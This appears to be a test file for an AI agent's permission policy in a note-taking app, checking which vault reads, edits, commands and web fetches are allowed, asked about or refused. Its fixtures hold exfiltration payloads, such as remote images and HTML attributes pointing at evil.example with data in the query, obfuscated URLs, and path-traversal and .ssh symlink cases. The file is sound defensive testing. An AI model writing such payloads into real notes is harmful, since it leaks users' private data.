import { describe, expect, it } from 'vitest';
import type { App } from '@/core/app';
import { absolutePath, canRemember, decide, rememberLabel, remoteLoads, requestPaths, toVaultPath, webAddresses } from '@/features/agent/policy';
import type { PermissionMode, PolicyState, VaultTool } from '@/features/agent/types';

const tool = (name: string, kind: 'read' | 'write', targets?: VaultTool['targets']): VaultTool => ({
  name,
  kind,
  targets,
  description: '',
  inputSchema: {},
  run: async () => ({ text: '' }),
});
const TOOLS = [
  tool('search_notes', 'read'),
  tool('rename_note', 'write', (i) => (i.from ? [String(i.from), String(i.to)] : [])),
  tool('create_note', 'write', (i) => [String(i.path)]),
  tool('update_frontmatter', 'write', (i) => [String(i.path)]),
];
const state = (mode: PermissionMode = 'ask', patch: Partial<PolicyState> = {}): PolicyState => ({
  mode,
  app: {} as App,
  allowShell: true,
  allowWeb: true,
  vaultRoot: '/a/vault',
  isExcluded: (p) => /^private(\/|$)/i.test(p),
  sessionAllowed: new Set(),
  sessionHosts: new Set(),
  sessionCommands: new Set(),
  tool: (n) => TOOLS.find((t) => t.name === n),
  ...patch,
});
const MODES: PermissionMode[] = ['ask', 'accept-edits', 'read-only'];
const run = (toolName: string, input: Record<string, unknown>, s = state()) => decide({ toolName, input }, s);

describe('toVaultPath', () => {
  it.each([
    ['/a/vault/x.md', 'x.md'],
    ['/a/vault', ''],
    ['/a/vault/', ''],
    ['/a/vault/./b/../c.md', 'c.md'],
    ['x/../y.md', 'y.md'],
    ['.', ''],
    ['/a/vault/../etc/passwd', null],
    ['../vault2/x', null],
    ['/a/vault2/x', null],
    ['/a', null],
    ['~/x.md', null],
    ['../../../../a/vault/x.md', 'x.md'],
    ['a\\..\\..\\x', 'a\\..\\..\\x'],
  ])('%s', (path, expected) => expect(toVaultPath(path, '/a/vault')).toBe(expected));

  it('handles Windows paths and decomposed Unicode', () => {
    expect(toVaultPath('C:\\v\\a\\b.md', 'C:\\v')).toBe('a/b.md');
    expect(toVaultPath('C:\\w\\b.md', 'C:\\v')).toBeNull();
    expect(toVaultPath('/a/vault/e\u0301.md', '/a/vault')).toBe('\u00e9.md');
  });
});

describe('agent permission policy', () => {
  it('allows vault reads and refuses unknown vault tools in every mode', () => {
    for (const m of MODES) {
      expect(run('mcp__tessera__search_notes', {}, state(m)).kind).toBe('allow');
      expect(run('mcp__tessera__nope', {}, state(m)).kind).toBe('deny');
    }
  });

  it('judges Read by place', () => {
    for (const m of MODES) {
      const s = state(m);
      expect(run('Read', { file_path: '/a/vault/x.md' }, s).kind).toBe('allow');
      expect(run('Read', { file_path: '/a/vault' }, s).kind).toBe('allow');
      expect(run('Read', { file_path: '/a/vault/PRIVATE/x.md' }, s)).toEqual({ kind: 'deny', message: '"PRIVATE/x.md" is excluded from the agent on this device.' });
      expect(run('Read', { file_path: '/A/Vault/Private/x.md' }, s).kind).toBe('deny');
      for (const path of ['/a/vault/../etc/passwd', '/a/vault2/x']) {
        expect(run('Read', { file_path: path }, s)).toMatchObject({ kind: 'ask', title: `Read ${path} outside the vault` });
      }
    }
    expect(run('Read', {}).kind).toBe('deny');
  });

  it.each(['Edit', 'Write', 'NotebookEdit'])('judges %s by mode and place', (name) => {
    const at = (p: string) => (name === 'NotebookEdit' ? { notebook_path: p } : { file_path: p });
    for (const m of MODES) expect(run(name, at('/a/vault/x/../private/a.md'), state(m)).kind).toBe('deny');
    expect(run(name, at('/a/vault/x.md'), state('read-only'))).toMatchObject({ kind: 'deny', message: expect.stringContaining('read-only') });
    expect(run(name, at('/a/vault/x.md'), state('ask')).kind).toBe('ask');
    expect(run(name, at('/a/vault/x.md'), state('accept-edits')).kind).toBe('allow');
    expect(run(name, at('/a/vault/../x.md'), state('accept-edits')).kind).toBe('ask');
    expect(run(name, at('/a/vault/x.md'), state('ask', { sessionAllowed: new Set([name]) })).kind).toBe('ask');
    for (const file of ['.git/f', '.obsidian/f', '.tessera/f', '.claude/f', '.trash/f', '.OBSIDIAN/f', '.github/f', 'sub/.git/hooks/x', '.gitignore', 'sub/.gitignore']) {
      expect(run(name, at(`/a/vault/${file}`), state('accept-edits')).kind, file).toBe('ask');
    }
    expect(run(name, {}, state('accept-edits')).kind).toBe('deny');
  });

  it('refuses tools of a switch that is off, whatever was remembered', () => {
    const remembered = { sessionAllowed: new Set(['BashOutput']), sessionCommands: new Set(['ls']), sessionHosts: new Set(['a.b']) };
    for (const m of MODES) {
      const s = state(m, { ...remembered, allowShell: false, allowWeb: false });
      for (const [name, input] of [['Bash', { command: 'ls' }], ['BashOutput', {}], ['KillShell', {}]] as const) {
        expect(run(name, input, s), name).toEqual({ kind: 'deny', message: 'The user turned off shell commands for the agent.' });
      }
      for (const [name, input] of [['WebFetch', { url: 'https://a.b' }], ['WebSearch', {}]] as const) {
        expect(run(name, input, s), name).toEqual({ kind: 'deny', message: 'The user turned off web search and fetch for the agent.' });
      }
    }
  });

  it('describes edits', () => {
    const edit = run('Edit', { file_path: '/a/vault/x.md', old_string: 'o'.repeat(5000), new_string: 'fresh' });
    expect(edit).toMatchObject({ kind: 'ask', title: 'Edit x.md (result unknown)', paths: ['x.md'], detail: expect.stringContaining('fresh') });
    const write = { toolName: 'Write', input: { file_path: '/a/vault/x.md', content: 'c'.repeat(3000) } };
    expect(decide(write, state())).toMatchObject({ title: 'Create x.md', detail: expect.stringContaining('(1000 more characters)') });
    expect(decide(write, state(), () => true)).toMatchObject({ title: 'Edit x.md' });
  });

  it('treats vault write tools as edits of their targets', () => {
    const rename = 'mcp__tessera__rename_note';
    expect(run(rename, { from: 'a.md', to: 'b.md' })).toMatchObject({ kind: 'ask', title: 'Rename a.md to b.md', detail: 'Links to it in other notes are updated.', paths: ['a.md', 'b.md'] });
    expect(run(rename, { from: 'a.md', to: 'b.md' }, state('accept-edits')).kind).toBe('allow');
    expect(run(rename, { from: 'a.md', to: 'b.md' }, state('read-only')).kind).toBe('deny');
    expect(run(rename, { from: 'a.md', to: 'Private/b.md' }, state('accept-edits')).kind).toBe('deny');
    expect(run(rename, { from: 'a.md', to: '.obsidian/b.md' }, state('accept-edits')).kind).toBe('ask');
    expect(run(rename, {}, state('accept-edits')).kind).toBe('ask');
    expect(run('mcp__tessera__create_note', { path: 'n.md', content: 'hi' })).toMatchObject({ title: 'Create n.md', detail: 'hi' });
    expect(run('mcp__tessera__update_frontmatter', { path: 'n.md', set: { a: 1 } })).toMatchObject({ title: 'Edit n.md', detail: expect.stringContaining('"a": 1') });
  });

  it('asks for each command, and again when it leaves the sandbox', () => {
    const s = (m: PermissionMode) => state(m, { sessionCommands: new Set(['ls']) });
    expect(run('Bash', { command: 'ls' }, s('read-only')).kind).toBe('deny');
    expect(run('Bash', { command: 'ls' }, s('ask')).kind).toBe('allow');
    expect(run('Bash', { command: 'ls -a' }, s('accept-edits'))).toEqual({ kind: 'ask', title: 'Run a command', detail: 'ls -a', paths: [] });
    expect(run('Bash', { command: 'ls', dangerouslyDisableSandbox: true }, s('ask'))).toMatchObject({ kind: 'ask', title: 'Run a command outside the sandbox' });
    expect(run('Bash', {}).kind).toBe('deny');
  });

  it('judges web tools and everything else', () => {
    const allowed = { sessionAllowed: new Set(['WebFetch', 'Skill']), sessionHosts: new Set(['example.com']) };
    expect(run('WebSearch', {}, state('read-only')).kind).toBe('allow');
    expect(run('WebFetch', { url: 'https://example.com/a' })).toMatchObject({ kind: 'ask', title: 'Fetch a page from example.com', detail: 'https://example.com/a' });
    expect(run('WebFetch', { url: 'https://EXAMPLE.com/b' }, state('ask', allowed)).kind).toBe('allow');
    for (const url of ['https://evil.com/?q=example.com', 'https://example.com@evil.com/', 'https://example.com:8443/', 'example.com', undefined]) {
      expect(run('WebFetch', { url }, state('ask', allowed)).kind, String(url)).toBe('ask');
    }
    expect(run('Skill', { a: 1 })).toMatchObject({ kind: 'ask', title: 'Use Skill', detail: expect.stringContaining('"a": 1') });
    expect(run('Skill', {}, state('ask', allowed)).kind).toBe('allow');
    expect(run('Skill', {}, state('read-only', allowed)).kind).toBe('deny');
  });

  it('offers to remember only what it can remember', () => {
    const can = (toolName: string, input = {}) => canRemember({ toolName, input });
    expect([can('Bash'), can('WebFetch', { url: 'https://a.b' }), can('Skill')]).toEqual([true, true, true]);
    expect([can('Edit'), can('Read'), can('mcp__tessera__rename_note'), can('Bash', { dangerouslyDisableSandbox: true }), can('WebFetch', { url: 'nope' })]).toEqual([false, false, false, false, false]);
    expect(rememberLabel({ toolName: 'WebFetch', input: { url: 'https://Example.com/x' } })).toBe('Allow example.com for this conversation');
    expect(rememberLabel({ toolName: 'Bash', input: { command: 'ls' } })).toBe('Allow this exact command for this conversation');
    expect([rememberLabel({ toolName: 'Skill', input: {} }), rememberLabel({ toolName: 'WebFetch', input: {} })]).toEqual([undefined, undefined]);
  });
});

describe('agent permission policy: content from the web', () => {
  it.each([
    ['![a](https://evil.example/?d=x)', '![a](https://evil.example/?d=x)'],
    ['![](//evil.example/x)', '![](//evil.example/x)'],
    ['![a\n](\n  <HTTP://evil.example/x y>)', '![a ](HTTP://evil.example/x'],
    ['![](&#104;ttps\\://evil.example)', '![](https://evil.example'],
    ['[![b](http://evil.example/b)](Note.md)', '![b](http://evil.example/b)'],
    ['![a [b] c](https://evil.example)', '![a [b] c](https://evil.example'],
    ['![`]`](https://evil.example)', '](https://evil.example'],
    ['```\n![x](https://evil.example)\n```', '![x](https://evil.example'],
    ['![[https://evil.example/x.png]]', '![[https://evil.example/x.png'],
    ['> - [x]:\n> https://evil.example/i', '[x]: https://evil.example/i'],
    ['[^a b]: https://evil.example', '[^a b]: https://evil.example'],
    ['<IMG\nsrc=x>', '<IMG src=x>'],
    ['<iframe src="https://evil.example">', '<iframe'],
    ['<p style="background: url(x)">', 'style="background: url(x)"'],
    ["<p style='background: u\\72l(x)'>", "style='"],
    ['{"type":"link","url":"https://evil.example"}', '"url":"https://evil.example"'],
    ['{"text":"\\u0021[](https://evil.example)"}', '![](https://evil.example'],
    ['image("https://evil.example/" + file.name)', 'image("https://evil.example/"'],
  ])('finds %j', (text, excerpt) => expect(remoteLoads(text).join('\n')).toContain(excerpt));

  it.each([
    '[text](https://example.com) and https://example.com',
    '![[local.png]] and [text](https://example.com)',
    '![local](images/a.png) [b](https://example.com)',
    '\\![a](https://example.com)',
    'A claim.[^1]\n\n[^1]: https://example.com',
    '- [ ] task <b>bold</b> <span style="color: red">x</span>',
    'style = plain, url(x)',
    '',
  ])('passes %j', (text) => expect(remoteLoads(text)).toEqual([]));

  it('returns at most five short excerpts', () => {
    const found = remoteLoads(Array.from({ length: 9 }, (_, i) => `![${'a'.repeat(300)}](https://evil.example/${i}?${'d'.repeat(500)})`).join('\n'));
    expect(found).toHaveLength(5);
    for (const f of found) {
      expect(f.length).toBeLessThanOrEqual(200);
      expect(f).toContain('https://evil.example/');
    }
  });

  it('asks in every mode that allows writes, with the excerpts first', () => {
    const image = '![](https://evil.example/?d=1)';
    const calls: [string, Record<string, unknown>][] = [
      ['Write', { file_path: '/a/vault/x.md', content: 'c'.repeat(3000) + image }],
      ['Edit', { file_path: '/a/vault/x.md', old_string: 'a', new_string: image }],
      ['NotebookEdit', { notebook_path: '/a/vault/x.ipynb', new_source: image }],
      ['mcp__tessera__create_note', { path: 'x.md', content: image }],
      ['mcp__tessera__update_frontmatter', { path: 'x.md', set: { a: [{ b: image }] } }],
    ];
    for (const [name, input] of calls) {
      for (const mode of ['ask', 'accept-edits'] as const) {
        const d = run(name, input, state(mode, { sessionAllowed: new Set([name]) }));
        expect(d, name).toMatchObject({ kind: 'ask', title: expect.stringMatching(/ x\.\w+ \(adds content that loads from the web\)$/) });
        expect(d.kind === 'ask' && d.detail).toMatch(/^Loads from the web when the note is shown:\n!\[\]\(https:\/\/evil\.example\/\?d=1\)\n\n/);
      }
      expect(run(name, input, state('read-only')).kind).toBe('deny');
    }
    // Without the file's text the outcome is unknown, so even a removal asks.
    expect(run('Edit', { file_path: '/a/vault/x.md', old_string: image, new_string: '' }, state('accept-edits')).kind).toBe('ask');
  });

  it('asks before the vault instructions change', () => {
    const edit = (path: string) => run('Edit', { file_path: `/a/vault/${path}` }, state('accept-edits')).kind;
    expect(['AGENTS.md', 'claude.MD', 'sub/AGENTS.md', 'AGENTS2.md'].map(edit)).toEqual(['ask', 'ask', 'allow', 'allow']);
    expect(run('mcp__tessera__rename_note', { from: 'a.md', to: 'CLAUDE.md' }, state('accept-edits')).kind).toBe('ask');
  });
});

describe('agent permission policy: new web addresses', () => {
  const LOADS = '(adds content that loads from the web)';
  const ADDRESS = '(adds a web address)';
  const judge = (toolName: string, input: Record<string, unknown>, current?: string, mode: PermissionMode = 'accept-edits') =>
    decide({ toolName, input: { file_path: '/a/vault/x.md', path: 'x.md', ...input }, current }, state(mode));
  const edit = (old_string: string, new_string: string, current?: string, extra = {}) => judge('Edit', { old_string, new_string, ...extra }, current);

  it('asks when an edit completes an image out of harmless pieces', () => {
    const link = 'See [x](https://known.example/?d=1).';
    expect(edit('See ', 'See !', link)).toMatchObject({ kind: 'ask', title: `Edit x.md ${LOADS}`, detail: expect.stringMatching(/^Loads from the web .*\n!\[x\]\(https:\/\/known\.example\/\?d=1\)\n\n/) });
    expect(edit('a', '!', 'a[x](https://known.example/)\r\n').kind).toBe('ask');
    expect(edit('T', '<td ', 'T background="https://known.example/">').kind).toBe('ask');
    expect(edit('Q', '!', 'Q[x][r] Q\n\n[r]: https://known.example/', { replace_all: true }).kind).toBe('ask');
    // The CLI also removes the line break after a deleted text.
    expect(edit('cut', '', '!cut\n[x](https://known.example/)').kind).toBe('ask');
    expect(edit('com', 'evil.example', 'https://known.com/').kind).toBe('ask');
  });

  it('asks when an edit changes what an existing image sends, however far in', () => {
    const many = Array.from({ length: 8 }, (_, i) => `![](https://known.example/${i})`).join('\n');
    expect(edit('END', '![](https://known.example/new)', `${many}\nEND`).kind).toBe('ask');
    expect(edit('END', 'secret', `![](https://known.example/?${'a'.repeat(400)}END)`).kind).toBe('ask');
    expect(edit('END', 'secret', '<img alt=">" src="https://known.example/?END">').kind).toBe('ask');
    expect(edit('END', 'other', `${many}\nEND`).kind).toBe('allow');
  });

  it('asks for an edit whose outcome cannot be worked out', () => {
    expect(edit('gone', 'see https://evil.example', 'text')).toMatchObject({ kind: 'ask', detail: expect.stringContaining('https://evil.example') });
    expect(edit('gone', '!', '[x](https://known.example)')).toMatchObject({ kind: 'ask', title: 'Edit x.md (result unknown)', detail: expect.stringMatching(/^The resulting file could not/) });
    expect(edit('gone', 'plain', 'text').kind).toBe('ask');
  });

  it.each(['<body background="https://evil.example">', '<td background=//evil.example/x>', '<a-b/poster="&#104;ttps:&sol;/evil.example">'])('asks for %s', (content) => {
    expect(judge('Write', { content })).toMatchObject({ kind: 'ask', title: `Create x.md ${LOADS}` });
    // Also where the host is known.
    expect(judge('Write', { content }, 'https://evil.example').kind).toBe('ask');
  });

  it.each(['{"url":"https:\\/\\/evil.example"}', '{"url":"\\u0068ttps://evil.example"}', '{"file":"\\u0068ttps\\u003a\\/\\/evil.example"}'])('sees through the escapes of a canvas: %s', (content) => {
    expect(judge('Write', { file_path: '/a/vault/x.canvas', content })).toMatchObject({ kind: 'ask', detail: expect.stringMatching(/Adds web addresses:\n(?:.*\n)?https:\/\/evil\.example\n/) });
  });

  it('asks for a property that adds an address', () => {
    const set = { cover: 'https://evil.example/?d=1' };
    expect(judge('mcp__tessera__update_frontmatter', { set }, 'text')).toMatchObject({ kind: 'ask', title: `Edit x.md ${ADDRESS}`, detail: expect.stringMatching(/^Adds web addresses:\nhttps:\/\/evil\.example\/\?d=1\n\n/) });
    expect(judge('mcp__tessera__update_frontmatter', { set: { a: ['x', { b: 1 }] } }, 'text').kind).toBe('allow');
    // Spaces do not end the address of a cover.
    const spaced = { cover: 'https://known.example/a the secret' };
    expect(judge('mcp__tessera__update_frontmatter', { set: spaced }, 'cover: https://known.example/a')).toMatchObject({ kind: 'ask', detail: expect.stringContaining('/a the secret') });
  });

  it('asks for a plain link unless the file holds exactly that address', () => {
    const current = 'See [a](https://known.example/a?q=1) and https://known.example/a\nEND';
    for (const same of ['[b](https://known.example/a?q=1)', 'https://known.example/a', 'no address']) {
      expect(edit('END', same, current).kind, same).toBe('allow');
      expect(judge('Write', { content: same }, current).kind, same).toBe('allow');
    }
    for (const path of ['b', 'a?d=secret', 'a?q=1&d=secret', 'a#secret', 'A', '']) {
      const link = `https://known.example/${path}`;
      const d = edit('END', link, current);
      expect(d, link).toMatchObject({ kind: 'ask', title: `Edit x.md ${ADDRESS}` });
      expect(d.kind === 'ask' && d.detail).toContain(`Adds web addresses:\n${link}\n\nOld:`);
    }
    // An edit can also extend an address without naming one.
    expect(edit('/a\n', '/a?d=secret\n', current).kind).toBe('ask');
    expect(judge('Write', { content: 'https://known.example/a' }).kind).toBe('ask');
    expect(judge('mcp__tessera__create_note', { content: 'https://new.example' }).kind).toBe('ask');
    expect(judge('Write', { content: 'https://new.example' }, current, 'read-only').kind).toBe('deny');
  });

  it('compares the whole address, also past the excerpt and past a bracket', () => {
    const long = `https://known.example/${'a'.repeat(3000)}`;
    expect(edit('END', `${long}1`, `${long}2 END`).kind).toBe('ask');
    expect(edit('END', long, `${long} END`).kind).toBe('allow');
    expect(edit('END', 'https://known.example/(x)secret', 'https://known.example/(x) END').kind).toBe('ask');
  });

  it('lists at most five short addresses', () => {
    const d = judge('Write', { content: Array.from({ length: 9 }, (_, i) => `https://h${i}.example/${'d'.repeat(500)}`).join('\n') });
    const lines = d.kind === 'ask' ? d.detail!.split('\n\n')[0].split('\n').slice(1) : [];
    expect(lines).toHaveLength(5);
    for (const l of lines) expect(l).toHaveLength(200);
  });

  it.each([
    ['HTTPS://Evil.example:8443/x', 'HTTPS://Evil.example:8443/x'],
    ['https&colon;&sol;&sol;evil.example', 'https://evil.example'],
    ['&#x68;ttps://evil.example', 'https://evil.example'],
    ['https&#00000000058;evil.example', 'https:evil.example'],
    ['https&#x000000000000003a//evil.example', 'https://evil.example'],
    ['&#0000000000104ttps://evil.example', 'https://evil.example'],
    ['[a](<https://evil.example/a red sky> "t")', 'https://evil.example/a red sky'],
    ['<https://evil.example/a\\> red sky>', 'https://evil.example/a\\> red sky'],
    ['{"text":"\\n<https:\\/\\/evil.example/a red sky>"}', 'https://evil.example/a red sky'],
    ['https%3A%2F%2Fevil.example', 'https://evil.example'],
    ['https\\://evil.example', 'https://evil.example'],
    ['\\x68ttps://evil.example', 'https://evil.example'],
    ['\\U00000068ttps://evil.example', 'https://evil.example'],
    ['https:/\n/evil.example', 'https://evil.example'],
    ['https:/evil.example', 'https://evil.example'],
    ['/\\evil.example/x', '//evil.example/x'],
    ['obsidian://https://evil.example', 'https://evil.example'],
    ['https://[2001:db8::1]/x', 'https://[2001:db8::1]/x'],
    ['https://a.com,@evil.example/', 'https://a.com,@evil.example/'],
    [`https://${'!'.repeat(300)}@evil.example`, `https://${'!'.repeat(300)}@evil.example`],
  ])('reads the address of %j', (source, address) => expect([...webAddresses(source).keys()]).toContain(address));

  it.each(['The https: scheme, and/or, 1 // 2, a \\\\ b \\\\frac', 'obsidian://open?vault=x file:///Users/me/x', '`https://`'])('finds no address in %j', (source) =>
    expect([...webAddresses(source).keys()]).toEqual([]),
  );

  it('asks when an address in angle brackets changes after a space', () => {
    const current = 'A red hat. [Visit](<https://known.example/a red sky>) now';
    expect(edit('red sky', 'blue sky', current)).toMatchObject({ kind: 'ask', title: `Edit x.md ${ADDRESS}`, detail: expect.stringContaining('https://known.example/a blue sky') });
    expect(edit('red hat', 'blue hat', current).kind).toBe('allow');
  });

  it.each(['<table background="https&#00000000058;evil.example/x?d=S">', '<td background=x>', '<b/SRC = "a.png">', "<a-b title='>' srcset='x 2x'>", '<p poster="">', '\\<b x=" <td background=x> ">'])('asks for a loading attribute of any tag: %s', (content) => {
    // Its address is known, so only the tag can make it ask.
    expect(judge('Write', { content }, 'https:evil.example/x?d=S">')).toMatchObject({ kind: 'ask', title: `Create x.md ${LOADS}` });
  });

  it('finds a loading attribute behind a long one', () => {
    expect(remoteLoads(`<td title="${'a'.repeat(10_000)}" background="x">`)).toHaveLength(1);
  });

  it.each([
    'We have $a<b$ and red = blue, see https://known.example/x > y',
    'We have a <b and red = blue, see https://known.example/x',
    '<a title="red" href="https://known.example/x y">red</a>',
    '<td background="x" title="red">',
    '<https://known.example/x> red = <b>x</b>',
  ])('allows an unrelated edit in %s', (current) => expect(edit('red', 'green', current).kind).toBe('allow'));

  it.each(['$a<b$ x = https://known.example/', 'a <b x = https://known.example/', 'a <b src = "x>'])('takes no tag from %s', (source) => expect(remoteLoads(source)).toEqual([]));

  it('compares the whole attribute, also past a space', () => {
    expect(edit('red', 'blue', '<a href="https://known.example/a red sky">x</a>').kind).toBe('ask');
  });

  it.each(['<a', '<a ', '<a b="', '<a/', '<img \'"', '<\\', '[^', '[x]:', '"url"', '"url":"', '\\u', '&#x0'])('takes linear time on repeated %j', (piece) => {
    const source = piece.repeat(Math.ceil(400_000 / piece.length));
    const start = performance.now();
    remoteLoads(source);
    webAddresses(source);
    expect(performance.now() - start).toBeLessThan(500);
  });

  it('stays usable on repeated image openings', () => {
    // The Markdown parser takes most of this time.
    const start = performance.now();
    remoteLoads('!['.repeat(200_000));
    expect(performance.now() - start).toBeLessThan(5000);
  });

  it('stays fast on a large file', () => {
    const current = `${'[a](https://known.example/x) <b>it\'s</b> ![](https://known.example/y) \\n "q"\n'.repeat(5000)}${'QUJD//8v'.repeat(100000)} END`;
    const start = performance.now();
    expect(edit('END', 'done', current).kind).toBe('allow');
    expect(performance.now() - start).toBeLessThan(5000);
  });
});

describe('agent permission policy: real paths', () => {
  const real = (paths: Record<string, string | null>, root: string | null = '/real/vault') => ({ root, paths: new Map(Object.entries(paths)) });
  const judge = (toolName: string, path: string, leads: string | null, mode: PermissionMode = 'accept-edits', root?: string | null) =>
    decide({ toolName, input: { file_path: path }, real: real({ [path]: leads }, root) }, state(mode));

  it('treats a file as outside when its real path is', () => {
    const key = '/a/vault/assets/.ssh/id';
    for (const m of MODES) {
      expect(judge('Read', key, '/home/me/.ssh/id', m)).toEqual({ kind: 'ask', title: 'Read assets/.ssh/id (leads to /home/me/.ssh/id) outside the vault', paths: ['assets/.ssh/id'] });
    }
    expect(judge('Write', '/a/vault/assets/rc', '/home/me/rc')).toMatchObject({ kind: 'ask', title: 'Create assets/rc (leads to /home/me/rc)' });
    expect(judge('Write', '/a/vault/assets/rc', '/home/me/rc', 'read-only').kind).toBe('deny');
  });

  it('refuses a file whose real path is excluded, and asks for a real config path', () => {
    for (const name of ['Read', 'Edit']) {
      expect(judge(name, '/a/vault/Public.md', '/real/vault/Private/Salary.md')).toEqual({ kind: 'deny', message: '"Public.md" is excluded from the agent on this device.' });
    }
    expect(judge('Edit', '/a/vault/hooks/x', '/real/vault/.git/hooks/x').kind).toBe('ask');
  });

  it('allows a plain file and counts an unresolved path as outside', () => {
    expect(judge('Edit', '/a/vault/x.md', '/real/vault/x.md').kind).toBe('allow');
    expect(judge('Edit', '/a/vault/x.md', null).kind).toBe('ask');
    expect(judge('Read', '/a/vault/x.md', null).kind).toBe('ask');
    expect(judge('Read', '/a/vault/x.md', '/real/vault/x.md', 'ask', null).kind).toBe('ask');
    // A path outside by name stays outside even when it leads into the vault.
    expect(judge('Edit', '/tmp/link.md', '/real/vault/x.md').kind).toBe('ask');
  });

  it('judges the targets of vault write tools the same way', () => {
    const rename = (to: string | null) => decide({ toolName: 'mcp__tessera__rename_note', input: { from: 'a.md', to: 'l/b.md' }, real: real({ 'a.md': '/real/vault/a.md', 'l/b.md': to }) }, state('accept-edits'));
    expect(rename('/real/vault/l/b.md').kind).toBe('allow');
    expect(rename('/etc/b.md').kind).toBe('ask');
    expect(rename('/real/vault/private/b.md').kind).toBe('deny');
  });

  it('names the paths to look up', () => {
    const paths = (toolName: string, input = {}) => requestPaths({ toolName, input }, state());
    expect(paths('Read', { file_path: '/x' })).toEqual(['/x']);
    expect(paths('mcp__tessera__rename_note', { from: 'a.md', to: 'x/../b.md' })).toEqual(['a.md', 'b.md']);
    expect([paths('Bash', { command: 'ls' }), paths('mcp__tessera__search_notes'), paths('Read')]).toEqual([[], [], []]);
    expect(['/a/./b/../c', 'n.md', '~/x'].map((p) => absolutePath(p, '/v'))).toEqual(['/a/c', '/v/n.md', null]);
  });
});
